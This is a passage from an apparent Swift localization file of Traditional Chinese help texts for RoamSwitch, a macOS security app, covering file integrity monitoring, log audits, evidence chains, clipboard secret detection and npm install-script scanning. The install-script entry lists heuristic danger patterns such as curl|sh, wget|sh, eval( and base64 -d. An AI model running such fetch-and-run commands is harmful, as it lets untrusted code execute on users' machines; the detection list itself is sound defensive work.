                summary: "記錄 sudoers、SSH 設定、PAM、hosts 等重要檔案的 SHA-256 基準值──這些檔案幾乎不會因合法的作業系統更新或應用程式安裝而變動──並在任何修改、刪除或新增檔案時通知您。",
                details: """
                • 涵蓋檔案：`/etc/sudoers`、`/etc/sudoers.d/` 下的所有檔案、`/etc/pam.d/` 下的所有檔案、`/etc/ssh/sshd_config`、`/etc/ssh/sshd_config.d/` 下的所有檔案、`/etc/hosts`，以及 root 的 `~/.ssh/authorized_keys`。這些檔案僅限 root 讀取，因此由特權輔助工具計算雜湊值。
                • 觸發時機：`/etc`、`/etc/pam.d` 與 `/etc/ssh` 上的 FSEvents 會觸發近乎即時的重新掃描，並以每小時掃描一次作為後備。
                • 基準線：記錄第一次掃描時的狀態。偵測到的變更和刪除不會自動採用為新基準線，因此在人工確認之前會一直保持偵測狀態（同一狀態不會重複通知，再有變更會再次通知）。`/etc/ssh/sshd_config.d/` 下檔案的新增和刪除，通知一次後反映到基準線。sudoers、sudoers.d、PAM（`/etc/pam.d/`）和 root 的 authorized_keys 屬於受保護偵測：包括新增和刪除在內都不會自動納入，重複通知的抑制和維護時段也不會攔下其通知（feat_automation_safety）。為 sudo 啟用 Touch ID 時建立的 `/etc/pam.d/sudo_local` 也只通知一次，在納入之前保持偵測狀態。macOS 更新後 PAM 檔案發生變化時，通知中會註明。 要接受這些變更，請使用「惡意軟體防護」→「將重要檔案的基準更新為目前狀態…」，會先列出差異。
                • 盲點警告：若輔助工具連續 3 次掃描都無法連線，會告知您竄改偵測目前無法運作。
                • 備註：當連結保護執行於 hosts 備援模式時，RoamSwitch 本身可能會改寫其管理的 `/etc/hosts` 區段。LaunchAgent / Daemon 則由 feat_persistence_monitor_guard 負責。
                • 預設值：首次啟用 Pro 時自動開啟。選單：「惡意軟體防護」→「定期監控重要系統檔案是否遭竄改 (Pro)」。
                • SSH 線索：通知會附上同一時間段（自變更前 30 分鐘起）透過 SSH 登入的工作階段（來源、帳號、驗證方式、是否仍在連線）。這只是時間重疊帶來的線索，無法確定是否是該工作階段改動了檔案（本 Mac 不會記錄是哪個行程寫入的）。沒有發現 SSH 登入時，也會如實寫明。
                """,
                recommendation: "收到警告時，請確認是否是您自己所做的變更（例如 `sudo visudo` 或編輯設定檔）。若不是，請立即檢查該檔案的內容，並考慮變更密碼。"
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Mac 安全日誌審計（手動、範本異常偵測、AI 諮詢資料複製）",
                summary: "從 macOS 統一日誌中擷取 sudo 失敗、SSH 連線、Gatekeeper 封鎖、XProtect 偵測與驗證事件，同時列出新的日誌模式與頻率激增（範本異常）。免費版即可使用。",
                details: """
                • 開啟方式：「Mac 安全綜合診斷」→「📜 Mac 安全日誌審計…」，或 MCP 工具 `audit_security_logs`。
                • 期間：過去 24 小時、3 天或 7 天。
                • 摘要卡片：Sudo 失敗、SSH 連線、Gatekeeper 封鎖、XProtect 偵測、範本異常。可依類別篩選並搜尋。
                • 範本異常：透過遮蔽可變部分（IP 位址、十六進位位址、數字）將日誌行轉換為範本。會列出這台 Mac 從未見過的新模式（[新增]）與遠高於平常頻率的激增（[激增 z=…]，z 分數 3 以上）。每個範本的頻率在觀測 3 次後即完成學習，之後正常的量就不會再警告。
                • 白話判定：裝置端的規則式輔助工具會為非專業使用者總結結果，並列出具體的檢查重點（不使用外部 API）。
                • 輸出：「複製報告」「複製供 AI 諮詢的資料」（複製一段問題與日誌內容，供貼到 Claude、ChatGPT 等使用；RoamSwitch 本身不會傳送任何內容），以及「匯出 CSV (Pro)」。
                """,
                recommendation: "當持續收到可疑通知或 Mac 出現異常行為時執行此功能，並檢查是否有 XProtect 偵測或 sudo 失敗次數暴增的情況。"
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "定期記錄稽核 (Pro)",
                summary: "每小時在背景執行一次日誌審計。只通知種類與處理方式都明確的日誌，例如驗證失敗與權限變更；無法判斷種類的統計異常不會通知，只記錄在通知歷史中。",
                details: """
                • 執行間隔：每小時分析最近一小時。啟用約 10 秒後進行首次掃描，但這次包含 App 自身的啟動日誌，因此只學習，不通知。
                • 會通知的種類：sudo 被拒絕（密碼錯誤等）、SSH 登入失敗與成功、管理員驗證失敗、隱私權限被重設、Gatekeeper 阻擋、核心警告（panic、watchdog）、磁碟與檔案系統錯誤、App 反覆當機（同一個 App 在一次分析中 3 次以上）。嚴重程度依種類固定，不會隨統計值的大小而變。
                • 通知內容：依序為結論、處理方式、原因，接著是相關程序及其簽署、首次出現時間、同類記錄過去的頻率，以及顯示這些記錄的 `log show` 指令。
                • 只記錄在通知歷史中：以管理員權限執行（如管理員驗證成功）。無法判斷種類的新模式與頻率暴增，合併為「記錄稽核：無法分類的新模式：N」一筆記錄，不發通知。
                • 與手動審計的關係：與手動的「Mac 安全日誌審計」以及 MCP 的 `audit_security_logs` 共用同一套分析與學習資料。定期記錄稽核執行期間（設定已開啟且 Pro 有效），透過 MCP 的審計只檢查並回答，不變更學習資料，也不變更通知歷史。MCP 先發現的內容，下一次定期記錄稽核仍會通知您。
                • 預設值：首次啟用 Pro 授權時自動開啟。選單：「惡意軟體防護」→「定期記錄稽核 (Pro)」。
                """,
                recommendation: "收到通知後，把「確認」那一行的指令貼到「終端機」，即可查看對應的日誌行。如果是您自己的操作（自己的 sudo、自己的登入失敗），不需要處理。"
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "圍堵事件時間軸（統一記錄、MITRE ATT&CK 對應）",
                summary: "將四種自動回應（ARP 詐騙、勒索軟體誘餌檔案、XProtect 連動斷網、未知連接埠自動封鎖）統一記錄在裝置上的一份時間順序紀錄中，方便您日後回顧發生了什麼、採取了什麼行動，以及何時解除。",
                details: """
                • 記錄內容：時間、來源、嚴重程度、摘要、程序名稱與 PID（若已知）、採取的行動，以及解除時間與原因（手動解除、逾時自動解除，或加入允許清單）。
                • MITRE ATT&CK：僅在對應確定時才附上技術 ID（ARP 詐騙 = T1557；誘餌檔案遭刪除或重新命名 = T1485；加密 = T1486；其他竄改 = T1565）。不會猜測任何內容。
                • 儲存位置：`~/Library/Application Support/RoamSwitch/containment_incident_timeline.json`（保留最新 200 筆）。絕不會傳送到任何地方。
                • MCP 工具 `get_incident_timeline` 可取得這份統一時間軸（在氣隙期間可用於協助本機 AI 進行事件分析）。個別防護的歷史也可透過 `get_canary_status`、`get_port_anomaly_incidents` 與 `get_runtime_threat_status` 取得。
                • 儲存證據包時，該儲存會作為偵測記錄之下的一筆記錄加入，偵測記錄則帶有證據包名稱及其 manifest 的 SHA-256。只有在已知觸發記錄的 ID 時才會建立關聯，不會僅因時間相近而關聯。`get_incident_timeline` 僅在存在時才附帶 parentEventID、rootEventID 與 evidenceRefs。此外，`get_incident_timeline` 會把 evidenceRefs 所指的證據包與目前的錨鏈對照，並在 evidenceChecks 中回傳結果（matches、bundle_missing、manifest_altered、ref_changed、chain_broken、not_anchored、unchecked）；參照與目前的錨鏈不一致時，stale 為 true。
                • 記錄檔無法讀取時(損壞或沒有權限),會顯示為讀取失敗,而不是空清單(活動記錄視窗,以及 `get_incident_timeline` 中 recordFile 為 unreadable)。損壞的檔案會在寫入下一筆記錄之前另存為 .bak(不會被覆寫或刪除)。
                • 記錄鏈：每筆記錄都帶有上一筆記錄的雜湊（prevHash，SHA-256）。若記錄的一部分被改寫或刪除而導致鏈條對不上，活動記錄視窗會顯示橫幅，`get_incident_timeline` 會在 chain 和 chainBreak 中指出。這只是警告，能讀取的記錄仍全部顯示。由於沒有金鑰，無法分辨整個檔案被重寫的情況。
                • 監視中斷：產生記錄的偵測在記錄前 5 分鐘到後 1 分鐘之間輸入中斷（或目前正在中斷）時，會加上 blindNear，活動記錄中也會註明可能漏掉了相關事件。
                • 歸併方式：`get_incident_timeline` 的 incidents 除了依由啟動關係連到同一原因的程序和同一處理程序歸併外，還會把同一來源位址（SSH 來源、連接埠掃描來源、反向 Shell 的對端；60 分鐘以內）和同一 SSH 工作階段（sshSession）的記錄歸在一起。歸併是自動推測，並不證明是同一次攻擊。
                """,
                recommendation: "發生自動斷網後，請將此時間軸與通知歷史一併檢視，以找出原因並避免再次發生。"
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "受保護偵測、維護時段、自動應對的記錄與上限",
                summary: "必須由人確認的偵測（受保護偵測）在一處統一決定，其通知不會被攔下。所有自動阻斷、暫停與隔離都會被記錄並對照實際狀態確認，超出所設自動應對範圍的部分僅作為建議。",
                details: """
                • 受保護偵測：誘餌憑證（蜜罐權杖）被讀取，以及 sudoers 與 sudoers.d、PAM（`/etc/pam.d/`）、root 的 authorized_keys 的變更。它們不受重複通知抑制、維護時段與自動納入基準線的影響。macOS 更新後的 PAM 變更也不會自動納入，通知中會註明是在更新後發現的。只有「將重要檔案的基準更新為目前狀態…」會把它們納入基準線。
                • 維護時段：選單「恢復與解除安裝」→「開始維護時段…」。可選 1、2 或 4 小時，必須填寫原因。需要管理員密碼，由特權輔助程式以 root 權限儲存。在此期間，受保護偵測以外的通知不顯示橫幅也不發聲，只保留在通知歷史中，結束時顯示一次摘要。偵測與自動應對不會停止。
                • 自動應對的記錄：阻斷 SSH 連線來源、阻斷連接埠掃描來源、Air-Gap 隔離、暫停處理程序、鎖定 Web 伺服器帳號，皆由特權輔助程式在執行前後記錄（`/Library/Application Support/RoamSwitch/action_journal.jsonl`，僅 root 可讀寫）。每次執行後重新讀取 pf 規則（`pfctl -sr`）或處理程序狀態，只有確實生效時才標記為完成。輔助程式中途重新啟動時，會在啟動時根據實際狀態確認並補全記錄。檔案隔離由應用程式記錄在自己的記錄中。
                • 網路緊急復原：先依從新到舊的順序撤銷已記錄的網路應對（Air-Gap 隔離、SSH 來源阻斷、連接埠掃描來源阻斷），再復原原有各項。已暫停的處理程序與已鎖定的帳號，從各自的畫面復原。
                • 自動應對的上限：選單「恢復與解除安裝」→「自動應對的上限…」。設定自動執行的範圍（不執行／最多到阻斷來源／最多到暫停處理程序／最多到 Air-Gap 隔離）。超出的部分不執行，並通知「已將自動應對改為僅建議」（同一類每小時一次）。人工執行的應對不受限制。變更需要管理員密碼。
                • 以上各項都無法由 AI 代理（MCP）變更。
                """,
                recommendation: "如果已知施工或更新會使通知增多，請使用維護時段，結束後查看摘要與通知歷史。"
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "事件證據包與竄改偵測",
                summary: "對勒索軟體或執行階段威脅被封堵時自動儲存的證據包，事後用保存在證據包之外的鏈記錄檢查它們是否被更動。這是竄改偵測，不是竄改防止。",
                details: """
                • 儲存：封堵勒索軟體或執行階段威脅的同時，把行程清單、網路連線、監視資料夾中最近修改的檔案，以及（如果能識別）可疑行程開啟的檔案，儲存為 `~/Library/Application Support/RoamSwitch/incident-evidence/` 下的證據包。manifest.json 中包含每個檔案的 SHA-256。不包含封包擷取與行程記憶體。也會儲存可疑程序的 TCP 與 UDP 通訊端的位址、連接埠與狀態(`process/network.json`,不含傳送的內容)。例外：若開啟選用的「事前擷取封包」（預設關閉，Pro），會保存最近幾十秒的通訊，每個封包都在標頭末尾截斷（不含內容；`packet_preroll/`，附每個檔案的 SHA-256）。擷取本身會把每個封包的前 96 位元組（標頭，較短時還有內容的一小部分）只在最近很短的時間內寫入只有 root 能讀取的資料夾。
                • 關聯：manifest.json 會寫入觸發本次儲存的偵測記錄的 ID（僅在已知時）。在事件時間軸中，偵測記錄可依名稱指向此證據包。
                • 鏈：把證據包 manifest 的 SHA-256 連同上一行的雜湊，逐行寫入證據包之外的 `chain.log`（位於同一個 incident-evidence 資料夾，0600）。寫入在刷到磁碟（F_FULLFSYNC）之後才確定。
                • 檢查：唯讀的 MCP 工具 `get_forensic_evidence_bundles` 會為每個證據包回傳 `integrity`。值為 `verified`、`manifest_altered`、`artifact_altered:<名稱>`、`artifact_missing:<名稱>`、`not_anchored`（鏈建立之前的證據包，或其行被刪除）、`chain_broken`（鏈在中途斷開，可讀部分中沒有該證據包的行，因此無法檢查）。還會回傳整條鏈的 `chainOk`、`chainBrokenAt`，以及鏈中記錄但已消失的證據包 `missingBundles`。
                • 起始標記與鏈頭：新的日誌以起始標記（證據包 `@genesis` 的一行）開頭。在帶有起始標記的日誌中，標記之後擷取卻沒有對應行的證據包會顯示為 `anchor_removed`（該行被從末尾截掉）；標記之前的證據包仍為 `not_anchored`。`get_forensic_evidence_bundles` 和 `get_incident_timeline` 還會回傳鏈頭 `chainHead`（`seq` 為行數，`chain` 為最後一行的雜湊）。請把它保存在這台 Mac 之外，之後作為 `witness`（`SEQ:HASH`）傳回，`chainWitness` 即為 `consistent`、`truncated`（行數比之前少）、`diverged`（該行的雜湊不同）、`invalid` 或 `chain_broken`。每筆新行的鏈頭也會寫入系統日誌（標籤 `roamswitch-evidence`）。manifest 會記錄擷取耗時（`durationMs`）和每項證據完成的時間（`elapsedMs`）。
                • 鏈從中途開始不再銜接時：不會再向該日誌追加行（以免掩蓋是在哪裡斷開的）。該日誌會以 `chain-broken-` 開頭的名稱保留，然後開始新的日誌，並通知您一次。新日誌的開頭寫有所保留日誌的名稱和 SHA-256。保留的日誌不會被刪除。原因是日誌被改寫，或是以前版本的缺陷（可能同時儲存兩個證據包）。`get_forensic_evidence_bundles` 和 `get_incident_timeline` 會在 `earlierBrokenLogs` 中列出保留的日誌（`chainOk` 只針對目前使用的日誌）。在保留日誌斷開處之後儲存的證據包會顯示為 `chain_broken`。保留的日誌過多時不會開始新的日誌，請依通知所述將其移到其他資料夾。
                • 限制：這是竄改的「偵測」，不是「防止」。能同時改寫資料夾與日誌的人，可以編造出前後一致的歷史。
                """,
                recommendation: "對 `integrity` 不是 `verified` 的證據包，在將其作為證據使用之前，請先檢查資料夾是否被更動。鏈建立之前的證據包也會顯示 `not_anchored`。"
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "安全活動記錄(搜尋·篩選·時間軸圖表橫向檢視所有事件)",
                summary: "將圍堵事件時間軸與已確認的郵件附件惡意軟體偵測結果整合到同一畫面,可透過關鍵字搜尋、分類/嚴重程度篩選,並透過時間序列圖表向下鑽研查看。",
                details: """
                • 開啟方式:選單「Mac 安全綜合診斷」→「📈 安全活動日誌…」。
                • 資料來源:圍堵事件時間軸(feat_containment_incident_timeline,最新200筆)與網頁郵件下載防護(feat_webmail_download_guard)中已確認的惡意軟體偵測結果的合併清單。
                • 篩選條件:分類(ARP詐騙、勒索軟體誘餌檔案、XProtect連動Air-Gap、連接埠異常、ClickFix、執行記錄、勒索軟體熵值偵測、蜜罐憑證、瀏覽器憑證存取監控、反向 Shell 偵測、網路設定變更監控、危險下載)、嚴重程度(全部/info/warning/critical)、時間範圍(過去24小時/過去3天/過去7天/所有時間)、自由文字搜尋(對摘要、詳情、分類名稱進行不區分大小寫的子字串比對)。
                • 時間序列圖表:以長條圖顯示所選時間範圍內的偵測件數——時間跨度在72小時以內時以小時為單位,超過則以天為單位,自動切換。點擊某根長條可將清單縮小到該時段,再次點擊可取消篩選。
                • 顯示上限:最多顯示最新500筆(超出時會顯示提示訊息並建議縮小篩選範圍)。
                • 匯出:CSV匯出(Pro)。 在 CSV 匯出（通知歷程、日誌稽核、活動日誌、CVE 掃描等）中，以 =、+、-、@、定位字元或歸位字元開頭的儲存格前會加上 '，避免試算表軟體把它當作公式執行（npm 的 @scope/pkg 前也會加 '）。
                • 與相似畫面的差異:「Mac 安全日誌審計」針對的是另一個資料來源——macOS自身的統一記錄(sudo、SSH、Gatekeeper、XProtect)。「通知歷史」是RoamSwitch發出過的所有通知橫幅的7天記錄。本畫面是唯一可以橫向搜尋RoamSwitch自身圍堵判斷的地方。
                """,
                recommendation: "在發生自動斷網後用它回顧發生了什麼,或依分類、時間範圍比較偵測趨勢。"
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "通知歷史（過去一週）",
                summary: "保留 RoamSwitch 發出的每一則通知達 7 天，方便您回顧錯過的警告。像 EICAR 測試特徵碼偵測這類只記錄而不顯示橫幅的事件，也會出現在這裡。免費版即可使用。",
                details: """
                • 開啟方式：「Mac 安全綜合診斷」→「🔔 通知歷史…」。
                • 保留期限：7 天；每次記錄新項目時，會自動清除較舊的項目。
                • 內容：時間、標題與內文，包含威脅警示、連結保護連線事件、ClickFix 與機密金鑰偵測，以及自動斷網事件。
                • EICAR 測試特徵碼：這個無害的業界測試檔並非真正的威脅，因此不會被隔離或封鎖，也不會顯示橫幅；只會被記錄於此。無論是下載保護、快速掃描或排程掃描皆是如此。
                • 語言：標題和內文以 App 目前選擇的語言顯示，而不是記錄當時的語言。防護級別的切換和看門狗自動重新啟動的通知也會保留。在支援此功能之前記錄的通知維持記錄當時的語言。
                • AI 助理可透過 MCP 工具 `get_notification_history` 讀取此記錄。
                • 同類警告：只有連接埠號碼、位址等數值不同的同類警告，每 10 分鐘只顯示一次橫幅並發出一次聲音。未顯示的警告也每次都會記入此記錄。受保護偵測（feat_automation_safety）和隔離狀態的通知不受此限制。
                """,
                recommendation: "若在外出或忙碌時錯過了通知，可在此處查看。"
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "剪貼簿保護（API 金鑰貼上警告 & ClickFix 指令移除）",
                summary: "僅在裝置端監控剪貼簿，當偵測到已複製 API 金鑰或私密金鑰時發出警告，避免您誤貼上；當複製到詐騙網站要求您執行的惡意指令（ClickFix）時，會自動清除剪貼簿。免費版預設開啟。",
                details: """
                • 監控方式：約每秒檢查一次剪貼簿是否有變更。內容絕不會被傳送或儲存到任何地方。
                • 偵測的金鑰：OpenAI、Anthropic、GitHub、AWS、Hugging Face、Google AI / Gemini、Slack 與 Stripe 的 API 金鑰與權杖，以及 RSA / SSH 私密金鑰。另外還包括加密錢包助記詞（BIP39）與比特幣私鑰（WIF/BIP32），皆經過檢查碼驗證以降低誤判。
                • 機密金鑰：僅發出通知（「剪貼簿中偵測到機密金鑰」）；不會清除剪貼簿，因為外洩的金鑰日後仍可撤銷並重新產生。
                • ClickFix 指令：發出通知（「剪貼簿中偵測到可疑指令」）並立即清除剪貼簿，阻止您貼到 Terminal、指令碼編輯器、Spotlight 或其他任何地方。此功能與監控殼層歷史記錄的 feat_clickfix_guard 相輔相成。
                """,
                recommendation: "複製 API 金鑰後，請留意您要貼到哪裡，尤其是 AI 聊天室與網頁表單。若不小心分享出去，請立即撤銷並重新產生金鑰。"
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "手動機密資訊／API 金鑰洩露稽核（貼上文字或掃描整個資料夾）",
                summary: "隨選稽核工具，可即時檢查貼上的文字，或遞迴掃描整個資料夾，並顯示行號、遮蔽後的數值，以及各類金鑰的撤銷步驟。免費版即可使用。",
                details: """
                • 開啟方式：「惡意軟體防護」→「🔑 手動稽核機密資訊/API 金鑰洩露…」，或 MCP 工具 `audit_secrets`（帶入 `text` 或 `path`）。
                • 判斷方式：正規表示式加上夏農熵評分。偵測到的數值會以遮蔽方式顯示。
                • 資料夾掃描：`.git`、`node_modules`、`target`、`vendor`、`dist`、`build`、`__pycache__`、`venv` 會自動略過，超過 2 MB 的檔案與二進位檔亦然。
                • 權限說明：選擇桌面或下載項目等受保護資料夾時，會先於 macOS 的權限提示之前顯示一次性說明，告知為何需要此存取權，以及此掃描屬於 Zero Telemetry。
                • `audit_secrets` 在指定目錄時有選用的布林參數 `include_build_output`。資料夾的遞迴掃描為避免重複回報生成物而不檢查 dist 與 build，因此網站公開的檔案先前沒有被檢查。把 `include_build_output` 設為 true 後，還會讀取專案的 dist、build、out、.next/static, .output/public, .svelte-kit/output、public、static（都沒有時讀取該資料夾本身），尋找內嵌的 API 金鑰、私鑰與加密資產金鑰、JWT，以及不應出現在正式環境中的 source map（.map 檔案），並在結果中加入 `buildOutput`。找到的值只顯示前 4 個字元與長度。上限為單一檔案 5 MB、總計 200 MB、20,000 個檔案。符號連結只有在指向資料夾內部時才會跟隨。
                • 於背景執行緒運作，不會凍結介面。任何內容都不會被傳送出去。
                """,
                recommendation: "在發佈儲存庫或將程式碼貼到 AI 聊天室之前，先使用此工具檢查。"
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "套件 CVE 比對（Homebrew + 7 個生態系，含 npm / PyPI / crates.io，Zero Telemetry）",
                summary: "將已安裝的 Homebrew 套件，以及您指定的專案資料夾中的相依性鎖定檔，與裝置端保存的已知 CVE 對應表進行比對。掃描本身不會發出任何網路請求。免費版即可使用。",
                details: """
                • 開啟方式：「惡意軟體防護」→「📦 軟體包CVE比對（Homebrew）…」。相依性部分請在「相依性」分頁新增專案資料夾。
                • Homebrew：以 `brew list --versions` 的結果比對由真實 NVD 資料產生的 formula 對 CPE 對應表。結果會附上信心等級：confirmed（已驗證的對應表）或 gray（未驗證的關鍵字比對，可能為誤判）。
                • 相依性：解析 package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml，並與 npm、PyPI、crates.io、RubyGems、Packagist、Go、Maven 的已知 CVE 對應表比對（來源為 OSV.dev，CVSS 7.0 以上）。
                • 資料更新：CVE 對應表約每週從已簽署的清單取得一次，僅接收。取得之前會顯示尚未下載，且不會偵測到任何項目。
                • MCP 工具：`run_package_cve_scan`（Homebrew）與 `run_package_cve_scan_languages`（相依性，`watchedFolders` 參數）。
                • 什麼都沒檢查時:沒有 Homebrew、brew 失敗或沒有套件時,視窗會顯示灰色的「什麼都沒有檢查」,而不是綠色的「未發現」(`run_package_cve_scan` 的 homebrewInventory 為 brew_missing 或 brew_failed)。CVE 資料更新失敗時,視窗與選單會顯示上次成功更新的時間與失敗原因,`get_guard_status` 的 feedUpdates 中也有。
                • 更新停止時:如果更新程式對正在使用的資料超過一週沒有檢查(每週只取得一次的兩個 CVE 對照表為兩週;檢查失敗也算檢查過),選單會顯示一行警告,寫明該資料的名稱和最後一次檢查的時間。在 `get_guard_status` 中,signedUpdates 為 off(原因 state_stale),該資料在 feedUpdates 中為 stale: true。對象是套件 CVE 對照表和 Web 規則、連結保護自動更新開啟(Pro)時的連結名單,以及主動掃描開啟時的主動掃描 CVE 對照表。重新啟動 RoamSwitch 會立即檢查。從未檢查過的資料不算已停止,視窗會顯示尚未更新。
                • 自動檢查（Pro，預設開啟）：無需開啟視窗或使用 MCP，在已登記專案資料夾的鎖定檔寫入平靜後、啟動不久以及每天一次，自動檢查相依套件中是否有 CISA 已確認被利用（KEV）或 EPSS 在 0.9 以上、且沒有有效期內風險接受涵蓋的漏洞，並發出通知（CVE 對照表和 KEV 清單每天更新，所以未變動的鎖定檔也可能變為受影響）。不會傳送任何資料。每次檢查最多一則通知，已通知的內容不會重複（修補後再次出現會重新通知）。沒有 CVE 對照表的生態系視為未檢查，不會通知；未登記資料夾時什麼都不做（原因 no_folders_registered）。可用選單中的「自動檢查相依套件漏洞 (Pro)」關閉，狀態顯示在 `get_guard_status` 的 dependencyWatch 中。Linux 版有相同功能（由常駐程式執行，不區分 Pro）。
                • Node.js 本體:也會檢查 Homebrew 與 MacPorts 都不管理的 Node.js(官方安裝程式、nvm、fnm、Volta、asdf、mise、n,以及 /opt 等位置的 tarball)。版本不執行二進位檔而直接讀取,以 `node <版本>` 的形式加入 Homebrew 清單,並與同一對照表中 node 的列比對。沒有 Homebrew 的 Mac 上,找到的部分也算作「已檢查」。
                • PHP 本體:也會檢查 Homebrew 與 MacPorts 都不管理的 PHP(MAMP、XAMPP、/usr/local 或 /opt 下的 tarball 與原始碼編譯、phpbrew、asdf、phpenv、mise)。版本不執行二進位檔而直接讀取,以 `php <版本>` 的形式加入 Homebrew 清單,並與同一對照表中 php 的列比對。
                • 分級：MCP 結果中的每筆檢出都帶有 tier（kev = 列於 CISA 的 KEV，epss_high = EPSS 為 0.9 以上，info = 其他）。指定 `format: "sarif"` 可輸出 SARIF 2.1.0 格式。
                """,
                recommendation: "定期執行 Homebrew 掃描，在「相依性」分頁登錄開發中的專案，並儘快更新含有嚴重 CVE 的套件。"
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "相依鎖定檔案竄改監控 (Lockfile FIM, Pro)",
                summary: "透過 SHA-256 基準持續監控 package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json，偵測經由 CI 或供應鏈的外部竄改。僅限 Pro。",
                details: """
                • 開啟方式：在選單列「🔔/✅ 定期監控相依鎖定檔案是否遭竄改 (Pro)」項目中切換。
                • 監控對象：與「軟體包CVE比對」的「相依關係」分頁中登記的相同專案資料夾內的 package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json。不新增獨立的監控資料夾清單。
                • 偵測方式：透過 CryptoKit 進行 SHA-256 基準差異比對，結合 FSEvents 近即時偵測與每小時一次的備援掃描。
                • 通知緊急程度：若偵測時 npm/yarn/pnpm 本身正在執行，會記錄於通知歷史中並以靜音方式通知；未執行時的竄改則為一般緊急通知。無論何種情況，偵測本身都必定執行。
                • 若 Pro 授權失效將自動停用。
                • 接受變更:基準不會自動更新。如果是你自己做的變更(例如 npm install),請在選單列選擇「將鎖定檔基準更新為目前狀態…」,目前狀態就會成為基準。已通知的變更會被儲存,重新啟動 App 後不會重複同一則通知。
                • 沒有登錄任何監視資料夾時,什麼也不會監視。選單項目會顯示「未登錄監視資料夾」,`get_guard_status` 中該防護為 off(原因 no_folders_registered)。請在「軟體包CVE比對」中登錄專案資料夾。
                """,
                recommendation: "建議將重要專案登記到「軟體包CVE比對」的「相依關係」分頁中，並保持此功能開啟（啟用 Pro 後預設開啟）。"
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "安裝指令碼清單 (npm package.json lifecycle 指令碼, Pro)",
                summary: "列出 node_modules 下 package.json 宣告的 preinstall/install/postinstall/prepare 指令碼。目的是讓 npm install 時無條件執行的程式碼可見，並非威脅判定。僅限 Pro。",
                details: """
                • 開啟方式：選單「惡意軟體防護」→「📦 軟體包CVE比對（Homebrew）…」→「安裝指令碼 (npm) (Pro)」分頁。掃描對象與「相依關係」分頁相同。
                • 掃描範圍：node_modules 下一層（@scope/ 套件再多一層）。絕不深入套件自身巢狀的 node_modules。
                • 僅供參考的危險標記：符合 curl|sh、wget|sh、eval(、base64 -d、node -e 的指令會顯示 ⚠️ 標記——這僅是輕量啟發式判斷，並非定論，許多合法指令碼（如原生模組建置）也會命中。
                • 完全不進行任何網路連線，也絕不執行指令碼——純粹的靜態清單展示。
                • 與已確認狀態的差異：按下「將目前狀態標記為已確認」，會記錄此刻各套件的狀態（腳本內容只記錄雜湊，以及是否帶有已編譯的程式碼）。從下一次取得清單起，會顯示此後增加了安裝時執行的程式碼的套件：新增腳本、腳本內容改變、新增已編譯的程式碼（`binding.gyp`、`.node`、`.so`、`.dylib`、`.dll`、可執行檔），以及帶有其中任一項的新套件。已消失的腳本和套件不會顯示。只有人才能標記為已確認，取得清單和 MCP 工具都不會這樣做（MCP 的結果帶有 `drift` 和 `baselineAcceptedAt`）。記錄存放在 `~/Library/Application Support/RoamSwitch/package_install_baseline.json`（權限 0600）。
                • MCP 工具：`run_package_lifecycle_script_scan`（`watchedFolders` 參數，僅限 Pro）。
                • 自動檢查(Pro,預設開啟):即使不使用視窗或 MCP,也會在已登記專案資料夾中的 package.json、鎖定檔或 node_modules/.package-lock.json 變更並安靜下來後、啟動後不久以及每天一次,自動檢查安裝時執行的程式碼是否增加,以及相依套件名稱是否與知名套件相似,並發出通知(不連網,也不執行任何內容)。沒有已確認狀態的資料夾不會比較,只會提示一次「請確認並記錄」。只有人可以將狀態標記為已確認,自動檢查不會更動該記錄。可透過選單項目關閉。
                """,
                recommendation: "對標有 ⚠️ 的指令碼，請逐一確認該套件是否確實需要執行此操作。對不熟悉套件的 postinstall 指令碼請格外留意。"
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "npm 簽章/來源驗證 (npm audit signatures，選擇性啟用，Pro)",
                summary: "與 npm 註冊表通訊，驗證已安裝套件的簽章/來源。這是 RoamSwitch 中唯一與 npmjs.com 通訊的功能——預設關閉，需要明確選擇性啟用並在每次執行時確認。僅限 Pro。",
                details: """
                • 啟用方式：「📦 軟體包CVE比對」→「npm 簽章驗證（選擇性啟用）(Pro)」分頁中的「啟用 npm 簽章驗證」開關。這僅會解鎖每個專案資料夾的「執行稽核」按鈕，本身不會傳送任何內容。每次執行都會以「要與 npm 註冊表通訊嗎？」進行確認。
                • 執行內容：以目標資料夾為工作目錄執行 `npm audit signatures`，與 npm 註冊表 (registry.npmjs.org) 通訊。這是 RoamSwitch 中唯一與 npmjs.com 通訊的功能。
                • 輸出：原樣顯示 npm 指令的輸出（絕不自行解讀或定論）。若結束代碼非零，或輸出中包含「invalid」/「missing registry signature」等字樣，會顯示輕量級的注意提示。
                • 若找不到 npm 指令，會顯示提示安裝 Node.js/npm 的訊息。
                • MCP 工具：`run_npm_audit_signatures`（`directory` 參數，Pro 與選擇性啟用開關的雙重限制）。 `directory` 僅接受在 RoamSwitch 中登錄的專案資料夾內的路徑。npm 執行時將登錄庫固定為 registry.npmjs.org，忽略使用者/專案的 npm 設定，並設有 90 秒逾時。
                """,
                recommendation: "僅在部署前的相依性稽核，或懷疑發生供應鏈入侵的事件調查時啟用即可，無需一直保持開啟。"
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "npm/pnpm 安裝沙箱執行 (roamswitch-npm, Pro)",
                summary: "這是一個真正進行介入的包裝器,而非僅做偵測——僅將 preinstall/install/postinstall/prepare 腳本的執行限制在禁止連網的沙箱(sandbox-exec)中,實際代為執行安裝。僅限 Pro 版。",
                details: """
